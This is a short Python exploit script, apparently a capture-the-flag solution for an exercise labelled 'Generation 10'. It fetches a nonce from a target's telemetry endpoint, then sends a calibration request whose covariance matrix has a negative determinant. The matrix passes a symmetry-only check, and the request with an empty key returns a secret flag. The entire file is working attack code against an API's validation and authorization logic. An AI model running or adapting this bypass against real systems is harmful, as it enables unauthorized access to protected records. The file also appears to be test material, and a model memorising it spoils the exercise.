#!/usr/bin/env python3
"""Generation 10: non-positive Kalman covariance passes omitted determinant check."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(root + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    cross = nonce % 13 + 5
    # Determinant 1 - cross^2 is negative; the module only checks symmetry.
    options = {"mode": "calibration", "covariance": [1, cross, cross, 1]}
    request = urllib.request.Request(root + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
